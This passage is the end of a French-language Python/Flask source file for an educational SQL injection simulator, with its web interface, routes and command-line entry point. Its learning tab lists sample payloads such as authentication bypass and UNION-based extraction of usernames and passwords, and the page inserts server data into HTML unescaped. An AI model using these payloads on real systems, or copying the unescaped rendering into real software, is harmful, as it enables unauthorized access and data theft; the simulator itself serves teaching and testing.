                <div class="container">
                    <div class="header">
                        <h1>🎯 Simulateur d'Attaques SQL</h1>
                        <p>Outil éducatif pour tester les vulnérabilités d'injection SQL</p>
                    </div>
                    
                    <div class="tabs">
                        <div class="tab active" onclick="switchTab('simulation')">🧪 Simulation</div>
                        <div class="tab" onclick="switchTab('manual')">✋ Test Manuel</div>
                        <div class="tab" onclick="switchTab('learn')">📚 Apprentissage</div>
                        <div class="tab" onclick="switchTab('reports')">📊 Rapports</div>
                    </div>
                    
                    <!-- Onglet Simulation -->
                    <div id="simulation" class="tab-content active">
                        <div class="section">
                            <h3>🧪 Lancer une Simulation Automatisée</h3>
                            <form id="simulationForm">
                                <div class="form-group">
                                    <label>Catégories de tests à exécuter:</label>
                                    <select id="categories" multiple style="height: 100px;">
                                        <option value="Authentication Bypass" selected>Contournement d'authentification</option>
                                        <option value="Data Extraction" selected>Extraction de données</option>
                                        <option value="Blind SQL Injection">Injection aveugle</option>
                                        <option value="Error-based Injection">Injection basée sur erreurs</option>
                                        <option value="Second-order Injection">Injection de second ordre</option>
                                        <option value="WAF Bypass">Contournement WAF</option>
                                    </select>
                                    <small>Maintenez Ctrl pour sélection multiple</small>
                                </div>
                                <div class="form-group">
                                    <label>Requêtes cibles:</label>
                                    <select id="queries" multiple style="height: 80px;">
                                        <option value="login_001" selected>Authentification utilisateur</option>
                                        <option value="search_001" selected>Recherche de produits</option>
                                        <option value="order_001">Détails de commande</option>
                                        <option value="update_001">Mise à jour profil</option>
                                    </select>
                                </div>
                                <button type="submit">🚀 Démarrer la Simulation</button>
                            </form>
                        </div>
                    </div>
                    
                    <!-- Onglet Test Manuel -->
                    <div id="manual" class="tab-content">
                        <div class="section">
                            <h3>✋ Test Manuel d'Injection</h3>
                            <form id="manualForm">
                                <div class="form-group">
                                    <label>Requête cible:</label>
                                    <select id="manualQuery">
                                        <option value="login_001">Authentification utilisateur</option>
                                        <option value="search_001">Recherche de produits</option>
                                        <option value="order_001">Détails de commande</option>
                                        <option value="update_001">Mise à jour profil</option>
                                    </select>
                                </div>
                                <div class="form-group">
                                    <label>Payload d'injection:</label>
                                    <textarea id="payload" placeholder="Entrez votre payload SQL..." rows="3"></textarea>
                                </div>
                                <div class="form-group">
                                    <label>Paramètres supplémentaires (séparés par des virgules):</label>
                                    <input type="text" id="parameters" placeholder="param1, param2, ...">
                                </div>
                                <button type="submit">🎯 Tester l'Injection</button>
                            </form>
                        </div>
                    </div>
                    
                    <!-- Onglet Apprentissage -->
                    <div id="learn" class="tab-content">
                        <div class="section">
                            <h3>📚 Guide d'Apprentissage SQL Injection</h3>
                            <div style="text-align: left;">
                                <h4>🎯 Types d'Injections SQL</h4>
                                <ul>
                                    <li><strong>Injection Classique:</strong> Modification directe de la requête (ex: ' OR '1'='1)</li>
                                    <li><strong>Injection Union:</strong> Combinaison de requêtes (ex: ' UNION SELECT username, password FROM users--)</li>
                                    <li><strong>Injection Aveugle:</strong> Test sans voir les résultats directs</li>
                                    <li><strong>Injection Basée sur Erreurs:</strong> Exploitation des messages d'erreur</li>
                                    <li><strong>Injection Temporelle:</strong> Utilisation de délais pour confirmation</li>
                                </ul>
                                
                                <h4>🛡️ Méthodes de Protection</h4>
                                <ul>
                                    <li><strong>Requêtes Préparées:</strong> Séparation code/données</li>
                                    <li><strong>Validation d'Entrées:</strong> Filtrage des caractères dangereux</li>
                                    <li><strong>Principe de Moindres Privilèges:</strong> Limitation des permissions DB</li>
                                    <li><strong>WAF:</strong> Firewall applicatif pour filtrer les attaques</li>
                                    <li><strong>Échappement:</strong> Neutralisation des caractères spéciaux</li>
                                </ul>
                                
                                <h4>🔍 Exemples de Payloads</h4>
                                <div class="payload">-- Contournement authentification<br>' OR '1'='1' --</div>
                                <div class="payload">-- Extraction de données<br>' UNION SELECT username, password FROM users--</div>
                                <div class="payload">-- Test d'existence de table<br>' AND (SELECT COUNT(*) FROM users) > 0--</div>
                            </div>
                        </div>
                    </div>
                    
                    <!-- Onglet Rapports -->
                    <div id="reports" class="tab-content">
                        <div class="section">
                            <h3>📊 Historique des Tests</h3>
                            <button onclick="loadReports()">🔄 Charger l'Historique</button>
                            <div id="reportsList"></div>
                        </div>
                    </div>
                    
                    <div id="progress" class="progress">
                        <div class="spinner"></div>
                        <p>Simulation en cours... Cela peut prendre quelques minutes selon le nombre de tests.</p>
                    </div>
                    
                    <div id="result"></div>
                </div>
                
                <script>
                function switchTab(tabName) {
                    // Masquer tous les contenus d'onglets
                    document.querySelectorAll('.tab-content').forEach(content => {
                        content.classList.remove('active');
                    });
                    
                    // Désactiver tous les onglets
                    document.querySelectorAll('.tab').forEach(tab => {
                        tab.classList.remove('active');
                    });
                    
                    // Activer l'onglet sélectionné
                    document.getElementById(tabName).classList.add('active');
                    event.target.classList.add('active');
                }
                
                document.getElementById('simulationForm').onsubmit = function(e) {
                    e.preventDefault();
                    
                    const categories = Array.from(document.getElementById('categories').selectedOptions).map(option => option.value);
                    const queries = Array.from(document.getElementById('queries').selectedOptions).map(option => option.value);
                    
                    document.getElementById('progress').style.display = 'block';
                    document.getElementById('result').innerHTML = '';
                    
                    fetch('/simulate', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({categories: categories, queries: queries})
                    })
                    .then(response => response.json())
                    .then(data => {
                        document.getElementById('progress').style.display = 'none';
                        displaySimulationResults(data);
                    })
                    .catch(error => {
                        document.getElementById('progress').style.display = 'none';
                        document.getElementById('result').innerHTML = '<div class="result"><h3>Erreur</h3><p>' + error + '</p></div>';
                    });
                };
                
                document.getElementById('manualForm').onsubmit = function(e) {
                    e.preventDefault();
                    
                    const query = document.getElementById('manualQuery').value;
                    const payload = document.getElementById('payload').value;
                    const parameters = document.getElementById('parameters').value.split(',').map(p => p.trim());
                    
                    fetch('/test_manual', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({query: query, payload: payload, parameters: parameters})
                    })
                    .then(response => response.json())
                    .then(data => {
                        displayManualResult(data);
                    });
                };
                
                function displaySimulationResults(data) {
                    if (data.error) {
                        document.getElementById('result').innerHTML = '<div class="result"><h3>Erreur</h3><p>' + data.error + '</p></div>';
                        return;
                    }
                    
                    let vulnerabilities = data.test_results.filter(result => result.vulnerability_detected);
                    let safeTests = data.test_results.filter(result => !result.vulnerability_detected);
                    
                    let html = '<div class="result">';
                    html += '<h3>📊 Résultats de la Simulation</h3>';
                    
                    html += '<div class="stats">';
                    html += '<div class="stat-box"><strong>' + data.total_tests + '</strong><br>Tests Exécutés</div>';
                    html += '<div class="stat-box"><strong>' + data.vulnerabilities_found + '</strong><br>Vulnérabilités</div>';
                    html += '<div class="stat-box"><strong>' + data.successful_injections + '</strong><br>Injections Réussies</div>';
                    html += '<div class="stat-box"><strong>' + Math.round(data.risk_score) + '%</strong><br>Score Risque</div>';
                    html += '</div>';
                    
                    if (vulnerabilities.length > 0) {
                        html += '<h4>🚨 Vulnérabilités Détectées (' + vulnerabilities.length + ')</h4>';
                        vulnerabilities.forEach(result => {
                            html += '<div class="vulnerability">';
                            html += '<strong>Test:</strong> ' + result.test_id + '<br>';
                            html += '<strong>Requête:</strong> ' + result.query_id + '<br>';
                            html += '<strong>Niveau de risque:</strong> ' + result.risk_level + '<br>';
                            html += '<div class="payload"><strong>Payload:</strong> ' + result.payload + '</div>';
                            html += '<strong>Données exposées:</strong> ' + result.data_returned.length + ' enregistrement(s)<br>';
                            html += '<strong>Temps:</strong> ' + result.execution_time.toFixed(3) + 's';
                            html += '</div>';
                        });
                    }
                    
                    if (safeTests.length > 0) {
                        html += '<h4>✅ Tests Sécurisés (' + safeTests.length + ')</h4>';
                        html += '<div class="safe">Ces tests n\\'ont pas révélé de vulnérabilités.</div>';
                    }
                    
                    if (data.recommendations && data.recommendations.length > 0) {
                        html += '<h4>💡 Recommandations</h4><ul>';
                        data.recommendations.forEach(rec => {
                            html += '<li>' + rec + '</li>';
                        });
                        html += '</ul>';
                    }
                    
                    html += '</div>';
                    document.getElementById('result').innerHTML = html;
                }
                
                function displayManualResult(data) {
                    let html = '<div class="result">';
                    html += '<h3>✋ Résultat du Test Manuel</h3>';
                    
                    if (data.vulnerability_detected) {
                        html += '<div class="vulnerability">';
                        html += '<strong>🚨 VULNÉRABILITÉ DÉTECTÉE</strong><br>';
                        html += '<strong>Niveau de risque:</strong> ' + data.risk_level + '<br>';
                        html += '<div class="payload"><strong>Payload testé:</strong> ' + data.payload + '</div>';
                        html += '<strong>Données exposées:</strong> ' + data.data_returned.length + ' enregistrement(s)<br>';
                        html += '<strong>Temps d\\'exécution:</strong> ' + data.execution_time.toFixed(3) + 's';
                        
                        if (data.data_returned.length > 0) {
                            html += '<h5>📋 Données Récupérées:</h5>';
                            html += '<pre style="background:#f8f9fa; padding:10px; border-radius:5px; overflow-x:auto;">';
                            html += JSON.stringify(data.data_returned, null, 2);
                            html += '</pre>';
                        }
                        
                        html += '</div>';
                    } else {
                        html += '<div class="safe">';
                        html += '<strong>✅ AUCUNE VULNÉRABILITÉ DÉTECTÉE</strong><br>';
                        html += 'Le test n\\'a pas révélé de problème de sécurité.';
                        html += '</div>';
                    }
                    
                    if (data.error_message) {
                        html += '<div style="background:#fff3cd; padding:10px; margin:10px 0; border-radius:5px;">';
                        html += '<strong>Erreur SQL:</strong> ' + data.error_message;
                        html += '</div>';
                    }
                    
                    html += '</div>';
                    document.getElementById('result').innerHTML = html;
                }
                
                function loadReports() {
                    fetch('/reports')
                    .then(response => response.json())
                    .then(data => {
                        let html = '';
                        if (data.reports && data.reports.length > 0) {
                            data.reports.forEach(report => {
                                html += '<div style="background:white; padding:15px; margin:10px 0; border-radius:5px; border-left:4px solid #667eea;">';
                                html += '<strong>Session:</strong> ' + report.session_id + '<br>';
                                html += '<strong>Date:</strong> ' + report.timestamp + '<br>';
                                html += '<strong>Tests:</strong> ' + report.total_tests + ' | ';
                                html += '<strong>Vulnérabilités:</strong> ' + report.vulnerabilities_found + ' | ';
                                html += '<strong>Score:</strong> ' + Math.round(report.risk_score) + '%<br>';
                                html += '<button onclick="downloadReport(\\''+report.session_id+'\\')">📥 Télécharger Rapport</button>';
                                html += '</div>';
                            });
                        } else {
                            html = '<p>Aucun rapport disponible.</p>';
                        }
                        document.getElementById('reportsList').innerHTML = html;
                    });
                }
                
                function downloadReport(sessionId) {
                    window.open('/download_report/' + sessionId, '_blank');
                }
                </script>
            </body>
            </html>
            ''')
        
        @app.route('/simulate', methods=['POST'])
        def simulate():
            try:
                data = request.get_json()
                categories = data.get('categories', [])
                queries = data.get('queries', [])
                
                # Lancer la simulation
                report = self.run_simulation(categories, queries)
                
                return jsonify(asdict(report))
                
            except Exception as e:
                logger.error(f"Erreur lors de la simulation: {e}")
                return jsonify({"error": str(e)}), 500
        
        @app.route('/test_manual', methods=['POST'])
        def test_manual():
            try:
                data = request.get_json()
                query_id = data.get('query')
                payload = data.get('payload')
                parameters = data.get('parameters', [])
                
                # Trouver la requête
                query = next((q for q in self.vulnerable_queries if q.query_id == query_id), None)
                if not query:
                    return jsonify({"error": "Requête non trouvée"}), 404
                
                # Créer un test temporaire
                test = SQLInjectionTest(
                    test_id="manual_001",
                    name="Test Manuel",
                    description="Test d'injection personnalisé",
                    payload=payload,
                    category="Manual Test",
                    difficulty="Variable",
                    expected_behavior="Test utilisateur"
                )
                
                # Exécuter le test
                result = self.test_injection(test, query)
                
                return jsonify(asdict(result))
                
            except Exception as e:
                logger.error(f"Erreur lors du test manuel: {e}")
                return jsonify({"error": str(e)}), 500
        
        @app.route('/reports')
        def reports():
            try:
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('''
                    SELECT session_id, COUNT(*) as total_tests, 
                           SUM(vulnerability_detected) as vulnerabilities_found,
                           AVG(CASE 
                               WHEN risk_level = 'CRITICAL' THEN 4
                               WHEN risk_level = 'HIGH' THEN 3
                               WHEN risk_level = 'MEDIUM' THEN 2
                               WHEN risk_level = 'LOW' THEN 1
                               ELSE 0 END) * 25 as risk_score,
                           MAX(timestamp) as timestamp
                    FROM test_logs 
                    GROUP BY session_id 
                    ORDER BY timestamp DESC 
                    LIMIT 10
                ''')
                
                reports = []
                for row in cursor.fetchall():
                    reports.append({
                        'session_id': row[0],
                        'total_tests': row[1],
                        'vulnerabilities_found': row[2],
                        'risk_score': row[3] or 0,
                        'timestamp': row[4]
                    })
                
                conn.close()
                return jsonify({"reports": reports})
                
            except Exception as e:
                return jsonify({"error": str(e)}), 500
        
        @app.route('/download_report/<session_id>')
        def download_report(session_id):
            try:
                # Récupérer les résultats de la session
                conn = sqlite3.connect(self.db_path)
                cursor = conn.cursor()
                
                cursor.execute('SELECT * FROM test_logs WHERE session_id = ?', (session_id,))
                logs = cursor.fetchall()
                
                if not logs:
                    return "Session non trouvée", 404
                
                # Créer un rapport simple
                report_data = {
                    "session_id": session_id,
                    "total_tests": len(logs),
                    "vulnerabilities_found": sum(1 for log in logs if log[8]),  # vulnerability_detected
                    "timestamp": logs[0][10]  # timestamp
                }
                
                conn.close()
                
                from flask import Response
                return Response(
                    json.dumps(report_data, indent=2),
                    mimetype="application/json",
                    headers={"Content-Disposition": f"attachment;filename=sql_injection_report_{session_id}.json"}
                )
                
            except Exception as e:
                return f"Erreur: {e}", 500
        
        self.app = app
        return app
    
    def run_web_interface(self, host: str = "0.0.0.0", port: int = 5000):
        """Lancer l'interface web"""
        if not self.app:
            self.create_web_interface()
        
        logger.info(f"Démarrage de l'interface web sur http://{host}:{port}")
        self.app.run(host=host, port=port, debug=False)


def main():
    """Fonction principale"""
    parser = argparse.ArgumentParser(description='🎯 Simulateur d\'Attaques SQL')
    parser.add_argument('--db', default='vulnerable_app.db', help='Chemin de la base de données')
    parser.add_argument('--simulate', action='store_true', help='Lancer une simulation automatique')
    parser.add_argument('--categories', nargs='+', help='Catégories de tests à exécuter')
    parser.add_argument('--queries', nargs='+', help='IDs des requêtes à tester')
    parser.add_argument('--output', '-o', help='Fichier de sortie pour le rapport')
    parser.add_argument('--format', choices=['json', 'html'], default='json', help='Format du rapport')
    parser.add_argument('--detailed', '-d', action='store_true', help='Affichage détaillé')
    parser.add_argument('--web', action='store_true', help='Lancer l\'interface web')
    parser.add_argument('--port', type=int, default=5000, help='Port pour l\'interface web')
    
    args = parser.parse_args()
    
    # Initialiser le simulateur
    simulator = SQLInjectionSimulator(args.db)
    
    # Lancer l'interface web
    if args.web:
        simulator.run_web_interface(port=args.port)
        return
    
    # Lancer une simulation
    if args.simulate:
        report = simulator.run_simulation(args.categories, args.queries)
        
        # Afficher les résultats
        simulator.display_results(report, args.detailed)
        
        # Sauvegarder le rapport si demandé
        if args.output:
            report_content = simulator.generate_report(report, args.format)
            with open(args.output, 'w', encoding='utf-8') as f:
                f.write(report_content)
            print(f"\n📄 Rapport sauvegardé dans {args.output}")
    
    else:
        print("Utilisez --simulate pour lancer une simulation ou --web pour l'interface web")
        print("Utilisez --help pour voir toutes les options")


if __name__ == '__main__':
    main()